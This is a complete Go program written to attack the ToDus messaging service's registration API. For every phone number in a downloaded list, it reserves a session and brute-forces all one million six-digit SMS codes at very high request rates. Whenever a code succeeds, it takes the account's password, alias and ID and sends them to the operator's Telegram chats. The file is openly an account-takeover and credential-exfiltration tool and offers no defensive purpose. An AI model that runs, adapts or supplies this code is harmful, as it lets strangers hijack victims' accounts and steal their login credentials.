package main

import (
	"bufio"
	"bytes"
	"context"
	"crypto/rand"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"math/big"
	"net"
	"net/http"
	"os"
	"os/signal"
	"runtime"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
)

var (
	flagURL             = flag.String("url", "", "URL del TXT con números (uno por línea)")
	flagRate            = flag.Int("rate", 50000, "requests per second")
	flagWorkers         = flag.Int("workers", 50, "OTP workers per phone")
	flagOTPMax          = flag.Int("otp-max", 1_000_000, "OTP space size")
	flagCTTTL           = flag.Duration("ct-ttl", 300*time.Second, "ct TTL (0 = no expiry)")
	flagReserveInterval = flag.Duration("reserve-interval", 6*time.Second, "interval between reserves")
	flagAuth            = flag.String("auth", "http://127.0.0.1:1", "auth base URL")
	flagTimeout         = flag.Int("timeout-secs", 5, "HTTP timeout per request")
	flagMaxRetry        = flag.Int("max-retries", 2, "max retries per code")
	flagTGToken         = flag.String("tg-token", "", "Telegram bot token")
	flagTGChatID        = flag.String("tg-chat-id", "", "Telegram chat ID 1")
	flagTGChatID2       = flag.String("tg-chat-id-2", "", "Telegram chat ID 2")
	flagTGMinGap        = flag.Duration("tg-min-gap", 5*time.Second, "min gap between Telegram messages")
	flagTGProgressEvery = flag.Int("tg-progress-every", 100000, "send progress every N OTPs")
)

const (
	version = "21846"
	ua      = "ToDus 2.1.1 Auth"
)

func encVarint(n uint64) []byte {
	var out [10]byte
	i := 0
	for {
		b := byte(n & 0x7F)
		n >>= 7
		if n != 0 {
			out[i] = b | 0x80
		} else {
			out[i] = b
			return out[:i+1]
		}
		i++
	}
}

func encStr(field int, s string) []byte {
	hdr := encVarint(uint64(field<<3 | 2))
	ln := encVarint(uint64(len(s)))
	out := make([]byte, 0, len(hdr)+len(ln)+len(s))
	out = append(out, hdr...)
	out = append(out, ln...)
	out = append(out, s...)
	return out
}

func decMsg(data []byte) (map[int][][]byte, error) {
	fields := make(map[int][][]byte, 4)
	pos := 0
	for pos < len(data) {
		var tag uint64
		var shift uint
		for {
			if pos >= len(data) {
				return nil, fmt.Errorf("truncated tag")
			}
			b := data[pos]
			pos++
			tag |= uint64(b&0x7F) << shift
			if b&0x80 == 0 {
				break
			}
			shift += 7
		}
		fn := int(tag >> 3)
		wt := int(tag & 7)
		var val []byte
		switch wt {
		case 0:
			var v uint64
			shift = 0
			for {
				if pos >= len(data) {
					return nil, fmt.Errorf("truncated varint")
				}
				b := data[pos]
				pos++
				v |= uint64(b&0x7F) << shift
				if b&0x80 == 0 {
					break
				}
				shift += 7
			}
			val = encVarint(v)
		case 2:
			var ln uint64
			shift = 0
			for {
				if pos >= len(data) {
					return nil, fmt.Errorf("truncated len")
				}
				b := data[pos]
				pos++
				ln |= uint64(b&0x7F) << shift
				if b&0x80 == 0 {
					break
				}
				shift += 7
			}
			if pos+int(ln) > len(data) {
				return nil, fmt.Errorf("truncated payload")
			}
			val = data[pos : pos+int(ln)]
			pos += int(ln)
		default:
			return nil, fmt.Errorf("wt %d", wt)
		}
		fields[fn] = append(fields[fn], val)
	}
	return fields, nil
}

const tokenChars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"

func generateToken(n int) string {
	b := make([]byte, n)
	for i := range b {
		idx, _ := rand.Int(rand.Reader, big.NewInt(int64(len(tokenChars))))
		b[i] = tokenChars[idx.Int64()]
	}
	return string(b)
}

func buildClient(conns int) *http.Client {
	tr := &http.Transport{
		MaxIdleConns:        conns * 2,
		MaxIdleConnsPerHost: conns * 2,
		MaxConnsPerHost:     conns * 2,
		DisableCompression:  true,
		DialContext: (&net.Dialer{
			Timeout:   5 * time.Second,
			KeepAlive: 60 * time.Second,
		}).DialContext,
		IdleConnTimeout: 90 * time.Second,
	}
	return &http.Client{Transport: tr, Timeout: time.Duration(*flagTimeout) * time.Second}
}

func setHeaders(req *http.Request) {
	req.Header.Set("Content-Type", "application/octet-stream")
	req.Header.Set("Origin", "https://web.todus.cu")
	req.Header.Set("Referer", "https://web.todus.cu")
	req.Header.Set("User-Agent", ua)
}

type outcome int

const (
	outInvalid outcome = iota
	outTransient
	outFound
)

type OTPResult struct {
	Phone   string
	Code    string
	Passwd  string
	Alias   string
	ToDusID string
}

func extractPasswd(raw []byte) (passwd, alias, toDusID string) {
	f, err := decMsg(raw)
	if err != nil {
		return "", "", ""
	}
	if v, ok := f[1]; ok && len(v) > 0 {
		passwd = string(v[0])
	}
	if v, ok := f[2]; ok && len(v) > 0 {
		if sf, err := decMsg(v[0]); err == nil {
			if a, ok := sf[2]; ok && len(a) > 0 {
				alias = string(a[0])
			}
			if t, ok := sf[6]; ok && len(t) > 0 {
				toDusID = string(t[0])
			}
		}
	}
	return passwd, alias, toDusID
}

func reserve(ctx context.Context, client *http.Client, phone, ct string) (int, []byte, error) {
	body := encStr(1, phone)
	body = append(body, encStr(2, ct)...)

	req, err := http.NewRequestWithContext(ctx, "POST",
		*flagAuth+"/v2/auth/users.reserve", bytes.NewReader(body))
	if err != nil {
		return 0, nil, err
	}
	setHeaders(req)

	resp, err := client.Do(req)
	if err != nil {
		return 0, nil, err
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(resp.Body)
	return resp.StatusCode, raw, nil
}

func attemptRegister(ctx context.Context, client *http.Client,
	phone, ct string, code int) (outcome, *OTPResult, []byte, error) {

	body := encStr(1, phone)
	body = append(body, encStr(2, ct)...)
	codeStr := fmt.Sprintf("%06d", code)
	body = append(body, encStr(3, codeStr)...)

	req, err := http.NewRequestWithContext(ctx, "POST",
		*flagAuth+"/v2/auth/users.register", bytes.NewReader(body))
	if err != nil {
		return outTransient, nil, nil, err
	}
	setHeaders(req)

	resp, err := client.Do(req)
	if err != nil {
		return outTransient, nil, nil, err
	}
	defer resp.Body.Close()
	raw, err := io.ReadAll(resp.Body)
	if err != nil {
		return outTransient, nil, nil, err
	}

	switch {
	case resp.StatusCode == 200:
		passwd, alias, toDusID := extractPasswd(raw)
		if passwd == "" {
			return outInvalid, nil, raw, nil
		}
		return outFound, &OTPResult{
			Phone:   phone,
			Code:    codeStr,
			Passwd:  passwd,
			Alias:   alias,
			ToDusID: toDusID,
		}, raw, nil

	case resp.StatusCode == 404:
		if bytes.Contains(raw, []byte("sms-code-mismatch")) ||
			bytes.Contains(raw, []byte("invalid-code")) ||
			bytes.Contains(raw, []byte("invalid-ct")) {
			return outInvalid, nil, raw, nil
		}
		if len(raw) == 0 {
			return outInvalid, nil, raw, nil
		}
		return outTransient, nil, raw, fmt.Errorf("HTTP 404")

	case resp.StatusCode == 400:
		return outInvalid, nil, raw, nil

	case resp.StatusCode >= 500 || resp.StatusCode == 429 || resp.StatusCode == 408:
		return outTransient, nil, raw, fmt.Errorf("HTTP %d", resp.StatusCode)

	default:
		return outInvalid, nil, raw, nil
	}
}

// ===================== TELEGRAM =====================

type telegramBot struct {
	token   string
	chatIDs []string
	client  *http.Client
}

func newTelegramBot(token, chatID1, chatID2 string) *telegramBot {
	if token == "" {
		return nil
	}
	var ids []string
	if chatID1 != "" {
		ids = append(ids, chatID1)
	}
	if chatID2 != "" {
		ids = append(ids, chatID2)
	}
	if len(ids) == 0 {
		return nil
	}
	return &telegramBot{
		token:   token,
		chatIDs: ids,
		client:  &http.Client{Timeout: 15 * time.Second},
	}
}

func (tb *telegramBot) notify(text string) error {
	if tb == nil {
		return fmt.Errorf("telegram not configured")
	}
	var lastErr error
	for _, chatID := range tb.chatIDs {
		payload := map[string]any{
			"chat_id":                  chatID,
			"text":                     text,
			"parse_mode":               "HTML",
			"disable_web_page_preview": true,
		}
		b, _ := json.Marshal(payload)
		url := fmt.Sprintf("https://api.telegram.org/bot%s/sendMessage", tb.token)
		resp, err := tb.client.Post(url, "application/json", bytes.NewReader(b))
		if err != nil {
			lastErr = err
			fmt.Printf("[!] telegram err (chat=%s): %v\n", chatID, err)
			continue
		}
		resp.Body.Close()
		if resp.StatusCode != 200 {
			body, _ := io.ReadAll(resp.Body)
			lastErr = fmt.Errorf("telegram HTTP %d", resp.StatusCode)
			fmt.Printf("[!] telegram HTTP %d (chat=%s): %s\n", resp.StatusCode, chatID, truncate(string(body), 120))
		}
	}
	return lastErr
}

// ===================== TELEGRAM NOTIFIER (con throttling) =====================

type telegramNotifier struct {
	bot    *telegramBot
	mu     sync.Mutex
	queue  []string
	minGap time.Duration
}

func newTelegramNotifier(bot *telegramBot, minGap time.Duration) *telegramNotifier {
	n := &telegramNotifier{
		bot:    bot,
		minGap: minGap,
	}
	go n.run()
	return n
}

func (n *telegramNotifier) run() {
	ticker := time.NewTicker(n.minGap)
	defer ticker.Stop()
	for range ticker.C {
		n.mu.Lock()
		if len(n.queue) == 0 {
			n.mu.Unlock()
			continue
		}
		msg := n.queue[0]
		n.queue = n.queue[1:]
		n.mu.Unlock()
		if n.bot != nil {
			_ = n.bot.notify(msg)
		}
	}
}

func (n *telegramNotifier) Send(msg string) {
	if n == nil {
		return
	}
	n.mu.Lock()
	n.queue = append(n.queue, msg)
	if len(n.queue) > 200 {
		n.queue = n.queue[len(n.queue)-200:]
	}
	n.mu.Unlock()
}

func formatFoundMessage(r *OTPResult, raw []byte) string {
	hex := hexEncode(raw)
	// SIN OTP — solo datos del registro
	return fmt.Sprintf(
		"<b>✓ Registro exitoso</b>\n"+
			"<b>Número:</b> <code>%s</code>\n"+
			"<b>Passwd:</b> <code>%s</code>\n"+
			"<b>Alias:</b> <code>%s</code>\n"+
			"<b>toDusId:</b> <code>%s</code>\n"+
			"<b>Respuesta cruda (hex):</b>\n<code>%s</code>",
		htmlEscape(r.Phone), htmlEscape(r.Passwd),
		htmlEscape(r.Alias), htmlEscape(r.ToDusID), htmlEscape(hex),
	)
}

func htmlEscape(s string) string {
	s = strings.ReplaceAll(s, "&", "&amp;")
	s = strings.ReplaceAll(s, "<", "&lt;")
	s = strings.ReplaceAll(s, ">", "&gt;")
	return s
}

func hexEncode(data []byte) string {
	const hex = "0123456789abcdef"
	out := make([]byte, len(data)*2)
	for i, b := range data {
		out[i*2] = hex[b>>4]
		out[i*2+1] = hex[b&0x0F]
	}
	return string(out)
}

func truncate(s string, n int) string {
	if len(s) > n {
		return s[:n] + "..."
	}
	return s
}

// ===================== RATE LIMITER =====================

type tokenBucket struct {
	ch           chan struct{}
	burstPerTick int
	stopCh       chan struct{}
	wg           sync.WaitGroup
}

func newTokenBucket(rate int) *tokenBucket {
	burstPerTick := rate / 100
	if burstPerTick < 1 {
		burstPerTick = 1
	}
	bufSize := burstPerTick * 2
	return &tokenBucket{
		ch:           make(chan struct{}, bufSize),
		burstPerTick: burstPerTick,
		stopCh:       make(chan struct{}),
	}
}

func (tb *tokenBucket) Start() {
	tb.wg.Add(1)
	go func() {
		defer tb.wg.Done()
		ticker := time.NewTicker(10 * time.Millisecond)
		defer ticker.Stop()
		for {
			select {
			case <-tb.stopCh:
				return
			case <-ticker.C:
				for i := 0; i < tb.burstPerTick; i++ {
					select {
					case tb.ch <- struct{}{}:
					default:
					}
				}
			}
		}
	}()
}

func (tb *tokenBucket) Take(ctx context.Context) bool {
	select {
	case <-tb.ch:
		return true
	case <-ctx.Done():
		return false
	}
}

func (tb *tokenBucket) Stop() {
	close(tb.stopCh)
	tb.wg.Wait()
}

// ===================== PROCESS PHONE =====================

func processPhone(ctx context.Context, client *http.Client,
	phone string, tb *tokenBucket, notifier *telegramNotifier,
	progress *atomic.Int64, foundTotal *atomic.Int64) {

	// 1) reserve
	ct := generateToken(150)
	code, raw, err := reserve(ctx, client, phone, ct)
	if err != nil || code != 200 {
		fmt.Printf("[!] reserve %s: code=%d err=%v body=%s\n",
			phone, code, err, truncate(string(raw), 120))
		notifier.Send(fmt.Sprintf("[!] reserve %s: code=%d err=%v", phone, code, err))
		if *flagReserveInterval > 0 {
			select {
			case <-time.After(*flagReserveInterval):
			case <-ctx.Done():
			}
		}
		return
	}
	fmt.Printf("[✓] reserve %s OK\n", phone)
	notifier.Send(fmt.Sprintf("[✓] reserve %s OK", phone))

	if *flagReserveInterval > 0 {
		select {
		case <-time.After(*flagReserveInterval):
		case <-ctx.Done():
			return
		}
	}

	// 2) brute-force
	var (
		next  atomic.Int64
		found atomic.Bool
		wg    sync.WaitGroup
	)
	ctTime := time.Now()
	localProgress := atomic.Int64{}

	worker := func() {
		defer wg.Done()
		for {
			if found.Load() || ctx.Err() != nil {
				return
			}
			if *flagCTTTL > 0 && time.Since(ctTime) > *flagCTTTL {
				return
			}
			if !tb.Take(ctx) {
				return
			}
			n := next.Add(1) - 1
			if n >= int64(*flagOTPMax) {
				return
			}
			code := int(n)
			progress.Add(1)
			lp := localProgress.Add(1)

			if *flagTGProgressEvery > 0 && int(lp)%*flagTGProgressEvery == 0 {
				rate := float64(progress.Load()) / time.Since(ctTime).Seconds()
				notifier.Send(fmt.Sprintf("[*] %s: OTP=%d/%d (%.1f%%) | %.0f req/s",
					phone, lp, *flagOTPMax, float64(lp)/float64(*flagOTPMax)*100, rate))
			}

			oc, res, raw, _ := attemptRegister(ctx, client, phone, ct, code)

			switch oc {
			case outFound:
				found.Store(true)
				foundTotal.Add(1)
				fmt.Printf("\n[✓] %s → código %06d  passwd=%s  alias=%s\n",
					phone, code, res.Passwd, res.Alias)
				notifier.Send(formatFoundMessage(res, raw))
				return

			case outTransient:
				for attempt := 1; attempt < *flagMaxRetry && !found.Load() && ctx.Err() == nil; attempt++ {
					if !tb.Take(ctx) {
						return
					}
					oc2, res2, raw2, _ := attemptRegister(ctx, client, phone, ct, code)
					if oc2 == outFound {
						found.Store(true)
						foundTotal.Add(1)
						fmt.Printf("\n[✓] %s → código %06d (retry)  passwd=%s  alias=%s\n",
							phone, code, res2.Passwd, res2.Alias)
						notifier.Send(formatFoundMessage(res2, raw2))
						return
					}
					if oc2 == outInvalid {
						break
					}
				}

			case outInvalid:
			}
		}
	}

	wg.Add(*flagWorkers)
	for i := 0; i < *flagWorkers; i++ {
		go worker()
	}
	wg.Wait()
}

// ===================== DESCARGAR LISTA DE NÚMEROS =====================

func fetchPhoneList(ctx context.Context, client *http.Client, url string) ([]string, error) {
	req, err := http.NewRequestWithContext(ctx, "GET", url, nil)
	if err != nil {
		return nil, err
	}
	resp, err := client.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	if resp.StatusCode != 200 {
		body, _ := io.ReadAll(resp.Body)
		return nil, fmt.Errorf("HTTP %d: %s", resp.StatusCode, truncate(string(body), 200))
	}
	var phones []string
	sc := bufio.NewScanner(resp.Body)
	for sc.Scan() {
		line := strings.TrimSpace(sc.Text())
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		phones = append(phones, line)
	}
	if err := sc.Err(); err != nil {
		return nil, err
	}
	return phones, nil
}

// ===================== MAIN =====================

func main() {
	flag.Parse()
	runtime.GOMAXPROCS(runtime.NumCPU())

	ctx, cancel := signal.NotifyContext(context.Background(),
		syscall.SIGINT, syscall.SIGTERM)
	defer cancel()

	if *flagURL == "" {
		fmt.Println("[!] -url es obligatorio (URL del TXT con números)")
		os.Exit(1)
	}

	// descargar lista de números
	fmt.Printf("[*] Descargando lista de %s...\n", *flagURL)
	fetchClient := &http.Client{Timeout: 30 * time.Second}
	phones, err := fetchPhoneList(ctx, fetchClient, *flagURL)
	if err != nil {
		fmt.Printf("[!] error descargando lista: %v\n", err)
		os.Exit(1)
	}
	total := len(phones)
	fmt.Printf("[*] Lista descargada: %d números\n", total)
	if total == 0 {
		fmt.Println("[*] Lista vacía.")
		return
	}

	fmt.Printf("[*] Workers por número: %d\n", *flagWorkers)
	fmt.Printf("[*] Rate total: %d req/s\n", *flagRate)
	fmt.Printf("[*] Reserve interval: %v\n", *flagReserveInterval)
	fmt.Printf("[*] Auth: %s\n", *flagAuth)
	fmt.Printf("[*] Telegram: token=%v chat1=%v chat2=%v minGap=%v progressEvery=%d\n",
		*flagTGToken != "", *flagTGChatID != "", *flagTGChatID2 != "",
		*flagTGMinGap, *flagTGProgressEvery)

	client := buildClient(*flagWorkers)
	tg := newTelegramBot(*flagTGToken, *flagTGChatID, *flagTGChatID2)
	if tg == nil {
		fmt.Println("[!] Telegram no configurado — los resultados NO se enviarán")
	}
	notifier := newTelegramNotifier(tg, *flagTGMinGap)
	notifier.Send(fmt.Sprintf(
		"<b>[*] Run iniciado</b>\nLista: <code>%s</code>\nNúmeros: <code>%d</code>\nRate: <code>%d req/s</code>\nWorkers: <code>%d</code>\nReserve interval: <code>%v</code>\nAuth: <code>%s</code>",
		htmlEscape(*flagURL), total, *flagRate, *flagWorkers, *flagReserveInterval, htmlEscape(*flagAuth)))

	tb := newTokenBucket(*flagRate)
	tb.Start()
	defer tb.Stop()

	var (
		progress   atomic.Int64
		foundTotal atomic.Int64
		wg         sync.WaitGroup
	)
	t0 := time.Now()

	wg.Add(1)
	go func() {
		defer wg.Done()
		for i, phone := range phones {
			if ctx.Err() != nil {
				return
			}
			fmt.Printf("\n[*] Número %d/%d: %s\n", i+1, total, phone)
			notifier.Send(fmt.Sprintf("[*] Número %d/%d: %s", i+1, total, phone))
			processPhone(ctx, client, phone, tb, notifier, &progress, &foundTotal)
		}
	}()

	progTicker := time.NewTicker(5 * time.Second)
	defer progTicker.Stop()
	go func() {
		for {
			select {
			case <-ctx.Done():
				return
			case <-progTicker.C:
				pr := progress.Load()
				el := time.Since(t0).Seconds()
				rate := 0.0
				if el > 0 {
					rate = float64(pr) / el
				}
				fmt.Printf("[*] %5.1fs | OTP=%d | %.0f req/s | found=%d\n",
					el, pr, rate, foundTotal.Load())
			}
		}
	}()

	wg.Wait()

	el := time.Since(t0)
	fmt.Printf("\n[*] Terminado en %.1fs (%.1f min)\n", el.Seconds(), el.Minutes())
	fmt.Printf("[*] OTP probados: %d\n", progress.Load())
	fmt.Printf("[*] Encontrados: %d\n", foundTotal.Load())
	notifier.Send(fmt.Sprintf(
		"<b>[*] Run terminado</b>\nDuración: <code>%.1fs (%.1f min)</code>\nOTP probados: <code>%d</code>\nEncontrados: <code>%d</code>",
		el.Seconds(), el.Minutes(), progress.Load(), foundTotal.Load()))
}
